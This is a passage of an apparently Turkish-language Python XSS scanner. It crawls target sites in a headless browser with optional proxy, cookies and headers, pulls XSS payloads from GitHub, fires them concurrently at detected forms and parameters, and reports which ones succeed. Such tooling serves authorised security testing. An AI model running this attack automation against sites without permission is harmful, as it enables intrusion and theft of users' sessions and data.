        proxy_config = {"server": proxy} if proxy else None
        browser = await p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-gpu"], proxy=proxy_config)
        context = await browser.new_context(viewport=None, java_script_enabled=True, extra_http_headers=headers)
        if cookies:
            await context.add_cookies([{"name": k, "value": v, "url": base_urls[0]} for k, v in cookies.items()])
        
        test_urls = base_urls
        if crawl:
            console.print("[bold yellow]URL'ler taranıyor...[/bold yellow]")
            page = await context.new_page()
            test_urls = await crawl_urls(page, base_urls, seeds, level)
            await page.close()
            console.print(f"[bold green]{len(test_urls)} URL bulundu.[/bold green]")
        
        for base_url in test_urls:
            console.print(f"[bold yellow]Formlar ve parametreler tespit ediliyor ({base_url})...[/bold yellow]")
            page = await context.new_page()
            forms, params = await detect_forms_and_parameters(page, base_url, level, params_dict)
            await page.close()
            console.print(f"[bold green]{len(forms)} form ve {len(params)} parametre bulundu ({base_url}).[/bold green]")
            
            semaphore = asyncio.Semaphore(max_concurrent)
            
            async def test_with_semaphore(payload, index):
                async with semaphore:
                    page = await context.new_page()
                    try:
                        test_results = await test_xss_payload(page, base_url, track_url, payload, index, timeout, forms, params, test_websocket, cves, headers, cookies, data_dict, skip_dom, skip_reflect, verbose, proxy)
                        for result in test_results:
                            logging.info(f"Payload {index + 1}: {result}")
                        return test_results
                    finally:
                        await page.close()
            
            tasks = [test_with_semaphore(payload, i) for i, payload in enumerate(payloads)]
            task_results = await asyncio.gather(*tasks, return_exceptions=True)
            for sub_results in task_results:
                if isinstance(sub_results, list):
                    results.extend(sub_results)
        
        await browser.close()
    
    if output_format == "table":
        try:
            table = Table(title="XSS Test Sonuçları", box=HEAVY, style="green")
            table.add_column("Payload No", style="cyan", justify="center")
            table.add_column("Payload", style="magenta")
            table.add_column("URL", style="blue")
            table.add_column("Tür", style="yellow")
            table.add_column("Durum", style="green")
            table.add_column("CVE", style="white")
            
            for i, (success, payload, url, xss_type, cve_id) in enumerate(results):
                status = "[green]Çalıştı (200 OK)[/green]" if success else "[red]Çalışmadı[/red]"
                table.add_row(str(i + 1), payload, url, xss_type, status, cve_id)
            
            console.print(table)
        except Exception as e:
            console.print(f"[bold red]Hata: Tablo render edilirken sorun oluştu: {e}. Sonuçlar JSON olarak kaydediliyor.[/bold red]")
            save_results(results, "json", output_file or "xss_results.json")
    
    if output_format in ["json", "csv"]:
        save_results(results, output_format, output_file)
    
    return any(success for success, _, _, _, _ in results)

# Ana fonksiyon
async def main():
    check_dependencies()
    args = parse_arguments()
    if hasattr(args, 'help') and (args.help or args.h):
        return
    
    print_banner()
    show_warning()
    
    params = get_user_parameters(args)
    base_urls = params["base_urls"]
    max_concurrent = params["max_concurrent"]
    timeout = params["timeout"]
    payload_filter = params["payload_filter"]
    max_payloads = params["max_payloads"]
    output_format = params["output_format"]
    track_url = params["track_url"]
    test_websocket = params["test_websocket"]
    headers = params["headers"]
    cookies = params["cookies"]
    params_dict = params["params"]
    data_dict = params["data"]
    level = params["level"]
    seeds = params["seeds"]
    crawl = params["crawl"]
    skip_dom = params["skip_dom"]
    skip_reflect = params["skip_reflect"]
    log_file = params["log_file"]
    output_file = params["output_file"]
    update = params["update"]
    verbose = params["verbose"]
    cve_api_key = params["cve_api_key"]
    proxy = params["proxy"]
    
    console.print(Panel(
        f"[blue]Test Edilecek URL'ler: {', '.join(base_urls)}\n" \
        f"Takip URL: {track_url}\n" \
        f"Parametreler:\n" \
        f"  - Eşzamanlı test: {max_concurrent}\n" \
        f"  - Zaman aşımı: {timeout}ms\n" \
        f"  - Filtre: {payload_filter}\n" \
        f"  - Max Payload: {max_payloads if max_payloads > 0 else 'Tümü'}\n" \
        f"  - Çıktı: {output_format}\n" \
        f"  - WebSocket: {'Evet' if test_websocket else 'Hayır'}\n" \
        f"  - Başlıklar: {headers or 'Yok'}\n" \
        f"  - Çerezler: {cookies or 'Yok'}\n" \
        f"  - URL Parametreleri: {params_dict or 'Yok'}\n" \
        f"  - POST Verisi: {data_dict or 'Yok'}\n" \
        f"  - Tarama Seviyesi: {level}\n" \
        f"  - Tarama: {'Evet' if crawl else 'Hayır'}\n" \
        f"  - Başlangıç URL'leri: {seeds or 'Yok'}\n" \
        f"  - Log Dosyası: {log_file}\n" \
        f"  - Çıktı Dosyası: {output_file or 'Varsayılan'}\n" \
        f"  - Güncelleme: {'Evet' if update else 'Hayır'}\n" \
        f"  - Ayrıntı Seviyesi: {verbose}\n" \
        f"  - CVE API Anahtarı: {'Sağlandı' if cve_api_key else 'Yok'}\n" \
        f"  - Proxy: {proxy or 'Yok'}[/blue]",
        title="[bold blue]Test Özeti[/bold blue]",
        border_style="blue",
        box=HEAVY,
        expand=False
    ))
    
    console.print("[bold yellow]GitHub'dan XSS payload'ları çekiliyor...[/bold yellow]")
    payloads = fetch_xss_payloads(payload_filter, max_payloads, args.threads, proxy)
    if not payloads:
        console.print("[bold red]Hata: Hiç payload bulunamadı. Çıkış yapılıyor.[/bold red]")
        return
    
    console.print("[bold yellow]XSS ile ilgili CVE'ler çekiliyor...[/bold yellow]")
    cves = await fetch_cves(cve_api_key, proxy)
    console.print(f"[bold green]{len(cves)} CVE bulundu.[/bold green]")
    
    console.print(f"[bold green]{len(payloads)} payload bulundu. Test başlıyor...[/bold green]")
    
    found_vuln = await run_xss_tests(base_urls, track_url, payloads, max_concurrent, timeout, output_format, test_websocket, cves, headers, cookies, params_dict, data_dict, level, seeds, crawl, skip_dom, skip_reflect, log_file, output_file, verbose, proxy)
    
    if found_vuln:
        console.print("[bold red]UYARI: XSS açığı bulundu! Lütfen hedef sitenin güvenlik ekibine sorumlu bir şekilde bildirin.[/bold red]")
    else:
        console.print("[bold green]Tebrikler! Test edilen payload'larla açık bulunamadı.[/bold green]")

# Script'i çalıştır
if __name__ == "__main__":
    asyncio.run(main())